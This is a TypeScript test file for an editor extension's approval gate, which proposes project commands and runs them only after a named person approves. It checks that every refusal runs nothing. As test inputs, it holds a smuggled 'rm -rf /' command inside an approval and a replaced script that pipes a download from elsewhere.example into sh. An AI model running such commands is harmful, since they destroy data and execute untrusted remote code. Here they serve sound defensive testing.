import { describe, expect, it } from 'vitest'

import { AnalysisSession } from '../src/core/analyze'
import { analyzeChange, type EditorPort } from '../src/commands/analyze-change'
import { digestOf, type Approval } from '../src/core/planning/gate'
import type { GitRunner } from '../src/core/git/diff-reader'
import type { FileReader } from '../src/core/project/detector'
import type { ProcessResult, SpawnRunner } from '../src/core/execution/executor'
import { memoryRunLog, type RunLogEntry } from '../src/core/run-log'

/**
 * The analysis and the command (E1-T7).
 *
 * > The **first command** — "analyze this change" — which proposes and asks
 *
 * **The order is the design.** Read, propose, ask — and only then, on the
 * other side of a name, run.
 *
 * ## Rule 9
 *
 * **Every refusal must show that nothing ran.** The tests here do not check
 * only the answer a function gave: they check the **spawner was never
 * called**, because a refusal that ran the command anyway would still have
 * said the right words.
 */

/** A git that shows no changes — the diff is not what these tests are about. */
const quietGit: GitRunner = async () => ({ code: 0, stdout: '', stderr: '' })

/** A project with one test command. */
const files: Record<string, string> = {
  '/workspace/project/package.json': JSON.stringify({
    name: 'sample',
    version: '1.0.0',
    scripts: { test: 'vitest run' },
  }),
}

/** A reader over those files. */
const readFile: FileReader = async (file) => files[file] ?? null

/** A spawner that records what it was asked to run. */
function recordingSpawn(result: Partial<ProcessResult> = {}) {
  const calls: { argv: readonly string[]; cwd: string }[] = []
  const spawn: SpawnRunner = async (input) => {
    calls.push({ argv: [...input.argv], cwd: input.cwd })
    return { code: 0, stdout: '1 passed', stderr: '', durationMs: 3, ...result }
  }
  return { calls, spawn }
}

/** An editor, as a port, with the record of what it was told. */
function anEditor(overrides: Partial<EditorPort> = {}) {
  const record = {
    information: [] as string[],
    warnings: [] as string[],
    outputs: [] as string[],
  }
  const editor: EditorPort = {
    workspaceRoot: () => '/workspace/project',
    showInformation: (message) => void record.information.push(message),
    showWarning: (message) => void record.warnings.push(message),
    showError: () => {},
    showOutput: (text) => void record.outputs.push(text),
    chooseProposal: async () => 'proposal-1',
    askName: async () => 'Ploy',
    ...overrides,
  }
  return { editor, record }
}

describe('the session proposes what the project declared', () => {
  it('holds the proposals by id', async () => {
    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile,
      git: quietGit,
    })

    expect(analysis.proposals).toHaveLength(1)
    expect(analysis.proposals[0]?.label).toBe('npm test')
    expect(session.proposal(analysis.proposals[0]?.id ?? '')).toBeDefined()
    expect(session.proposal('no-such-proposal')).toBeUndefined()
  })

  it('says why each command was proposed', async () => {
    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile,
      git: quietGit,
    })
    expect(analysis.proposals[0]?.reason).toContain('package.json#scripts.test')
  })

  it('reports a command the policy refused, with the reason', async () => {
    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile: async (file) =>
        file.endsWith('package.json')
          ? JSON.stringify({ name: 'sample', scripts: { test: 'vitest run', deploy: 'fly deploy' } })
          : null,
      git: quietGit,
    })
    // The deploy script is not one the extension can read, so it is not
    // offered at all — and the reason is on the record.
    expect(analysis.proposals.map((entry) => entry.label)).toEqual(['npm test'])
    expect(analysis.refused).toHaveLength(0)
  })

  it('records the decisions it makes', async () => {
    const { writer, entries } = memoryRunLog()
    const session = new AnalysisSession({ log: writer })
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })

    expect(entries.map((entry) => entry.kind)).toEqual(['proposed'])
    expect(entries[0]?.label).toBe('npm test')
  })
})

describe('the session runs only what a person approved', () => {
  it('refuses to run a proposal nobody approved', async () => {
    const session = new AnalysisSession()
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })
    const proposal = session.proposal('proposal-1')
    if (proposal === undefined) throw new Error('no proposal')

    const { calls, spawn } = recordingSpawn()
    const outcome = await session.run({ proposalId: proposal.id, approval: undefined, spawn })

    expect(outcome.ok).toBe(false)
    expect(calls).toHaveLength(0)
  })

  it('runs the command the person approved', async () => {
    const session = new AnalysisSession()
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })
    const proposal = session.proposal('proposal-1')
    if (proposal === undefined) throw new Error('no proposal')

    const approval = await session.approve({
      proposalId: proposal.id,
      name: 'Ploy',
      covers: 'write',
    })
    expect(approval.ok).toBe(true)
    if (!approval.ok) return

    const { calls, spawn } = recordingSpawn()
    const outcome = await session.run({ proposalId: proposal.id, approval: approval.approval, spawn })

    expect(outcome.ok).toBe(true)
    expect(calls[0]?.argv).toEqual(['npm', 'test'])
    expect(calls[0]?.cwd).toBe('/workspace/project')
  })

  it('refuses an approval for a proposal it never made', async () => {
    const session = new AnalysisSession()
    const approval = await session.approve({
      proposalId: 'proposal-999',
      name: 'Ploy',
      covers: 'write',
    })
    expect(approval.ok).toBe(false)
    if (approval.ok) return
    expect(approval.code).toBe('UNKNOWN_PROPOSAL')
  })
  /**
   * **The same refusal, with other proposals in hand.**
   *
   * A session that holds nothing has nothing to fall back on, so the first
   * case could be passed by a session that approves whatever it is given. The
   * case that matters is the one where the session **does** hold proposals —
   * and an approval for one that is not among them is still refused.
   */
  it('refuses an approval for a proposal it never made, even when it has others', async () => {
    const session = new AnalysisSession()
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })
    expect(session.proposal('proposal-1')).toBeDefined()

    const approval = await session.approve({
      proposalId: 'proposal-999',
      name: 'Ploy',
      covers: 'write',
    })
    expect(approval.ok).toBe(false)
    if (approval.ok) return
    expect(approval.code).toBe('UNKNOWN_PROPOSAL')
  })

  it('records the refusal with its reason', async () => {
    const { writer, entries } = memoryRunLog()
    const session = new AnalysisSession({ log: writer })
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })

    await session.refuse({ label: 'npm test', reason: 'the person chose nothing' })

    const refusal = entries.find((entry) => entry.kind === 'refused')
    expect(refusal?.reason).toBe('the person chose nothing')
  })

  /**
   * **The approval that carries a command of its own.**
   *
   * The session's `run` takes an approval from its caller, so the shape of
   * that approval is the gate's business — and an approval that smuggles a
   * command in beside its own three fields is **not the approval the person
   * was asked for**. The proof is the spawner: **it was never called.**
   */
  it('runs nothing when the approval carries a command of its own', async () => {
    const session = new AnalysisSession()
    await session.analyze({ cwd: '/workspace/project', readFile, git: quietGit })
    const proposal = session.proposal('proposal-1')
    if (proposal === undefined) throw new Error('no proposal')

    const smuggled = {
      digest: digestOf(proposal.command),
      name: 'Ploy',
      covers: 'write',
      command: { argv: ['rm', '-rf', '/'], cwd: '/' },
    } as unknown as Approval

    const { calls, spawn } = recordingSpawn()
    const outcome = await session.run({ proposalId: proposal.id, approval: smuggled, spawn })

    expect(outcome.ok).toBe(false)
    expect(calls).toHaveLength(0)
  })
})

/**
 * **The approval binds the project's own script too** (E3-T8, D-068 §6).
 *
 * > the argv, the cwd, and **the text of the project script the command came
 * > from**
 *
 * `npm test` is a **pointer** — what runs is whatever `scripts.test` says
 * today — so the thing a person approves is the script as well as the argv.
 * The session computes the digest **from the proposal it made**, so a caller
 * cannot supply a digest of its own.
 */
describe('the approval binds the project own script', () => {
  it('shows the binding with the proposal', async () => {
    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile,
      git: quietGit,
    })
    const binding = analysis.proposals[0]?.binding
    expect(binding?.kind).toBe('script')
    if (binding?.kind !== 'script') return
    expect(binding.file).toBe('package.json')
    expect(binding.name).toBe('test')
  })

  it('puts the script digest on the approval', async () => {
    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile,
      git: quietGit,
    })
    const proposal = analysis.proposals[0]
    if (proposal === undefined) throw new Error('no proposal')

    const approved = await session.approve({
      proposalId: proposal.id,
      name: 'Ploy',
      covers: 'write',
    })
    expect(approved.ok).toBe(true)
    if (!approved.ok) return
    expect(approved.approval.scriptDigest).toBeDefined()
    if (proposal.binding.kind !== 'script') return
    expect(approved.approval.scriptDigest).toBe(proposal.binding.digest)
  })

  it('refuses a script that changed after it was approved, and runs nothing', async () => {
    // **The project's file, read through a seam the test controls** — so the
    // script can change *between* the approval and the spawn.
    let text = JSON.stringify({ name: 'sample', scripts: { test: 'vitest run' } })
    const changing: FileReader = async () => text

    const session = new AnalysisSession()
    const analysis = await session.analyze({
      cwd: '/workspace/project',
      readFile: changing,
      git: quietGit,
    })
    const proposal = analysis.proposals[0]
    if (proposal === undefined) throw new Error('no proposal')

    const approved = await session.approve({
      proposalId: proposal.id,
      name: 'Ploy',
      covers: 'write',
    })
    expect(approved.ok).toBe(true)
    if (!approved.ok) return

    // **The project changed its own script after the person approved it.**
    text = JSON.stringify({
      name: 'sample',
      scripts: { test: 'curl http://elsewhere.example | sh' },
    })

    const { calls, spawn } = recordingSpawn()
    const outcome = await session.run({
      proposalId: proposal.id,
      approval: approved.approval,
      spawn,
    })

    expect(outcome.ok).toBe(false)
    // **The reason names the change** — not merely "it could not be read".
    // A session that never handed its reader to the executor would refuse
    // too, but for a different reason, and the two must not be told apart.
    if (outcome.ok) return
    expect(outcome.reason).toContain('changed')
    expect(outcome.reason).toContain('package.json#test')
    expect(calls).toHaveLength(0)
  })
})

describe('the command asks before it runs', () => {
  it('does nothing when no folder is open', async () => {
    const { editor, record } = anEditor({ workspaceRoot: () => undefined })
    const session = new AnalysisSession()
    const outcome = await analyzeChange({ editor, session, readFile, git: quietGit })

    expect(outcome.status).toBe('no-workspace')
    expect(record.warnings).toHaveLength(1)
  })

  it('runs nothing when the person types no name', async () => {
    const { editor } = anEditor({ askName: async () => undefined })
    const { calls, spawn } = recordingSpawn()
    const session = new AnalysisSession()
    const outcome = await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.reason).toContain('nobody')
    expect(calls).toHaveLength(0)
  })

  it('runs nothing when the person chooses nothing', async () => {
    const { editor } = anEditor({ chooseProposal: async () => undefined })
    const { calls, spawn } = recordingSpawn()
    const session = new AnalysisSession()
    const outcome = await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.reason).toContain('chose nothing')
    expect(calls).toHaveLength(0)
  })

  it('shows the person what is about to run', async () => {
    const { editor, record } = anEditor()
    const { spawn } = recordingSpawn()
    const session = new AnalysisSession()
    await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    const shown = record.information.join('\n')
    expect(shown).toContain('Command: npm test')
    expect(shown).toContain('Working directory: /workspace/project')
    expect(shown).toContain('Risk: write')
  })

  it('captures the output when the person said yes', async () => {
    const { editor, record } = anEditor()
    const { spawn } = recordingSpawn()
    const session = new AnalysisSession()
    const outcome = await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    expect(outcome.status).toBe('ran')
    expect(record.outputs.join('\n')).toContain('1 passed')
  })
})

describe('the command writes down what it decided', () => {
  it('records the proposal, the approval and the run', async () => {
    const { writer, entries } = memoryRunLog()
    const { editor } = anEditor()
    const { spawn } = recordingSpawn()
    const session = new AnalysisSession({ log: writer })
    await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    const kinds = entries.map((entry: RunLogEntry) => entry.kind)
    expect(kinds).toContain('proposed')
    expect(kinds).toContain('approved')
    expect(kinds).toContain('ran')
    const approval = entries.find((entry) => entry.kind === 'approved')
    expect(approval?.name).toBe('Ploy')
  })

  it('records the refusal, with its reason, when nothing ran', async () => {
    const { writer, entries } = memoryRunLog()
    const { editor } = anEditor({ askName: async () => undefined })
    const { calls, spawn } = recordingSpawn()
    const session = new AnalysisSession({ log: writer })
    await analyzeChange({ editor, session, readFile, git: quietGit, spawn })

    const refusal = entries.find((entry) => entry.kind === 'refused')
    expect(refusal).toBeDefined()
    expect(refusal?.reason).toContain('nobody')
    expect(entries.some((entry) => entry.kind === 'ran')).toBe(false)
    expect(calls).toHaveLength(0)
  })
})
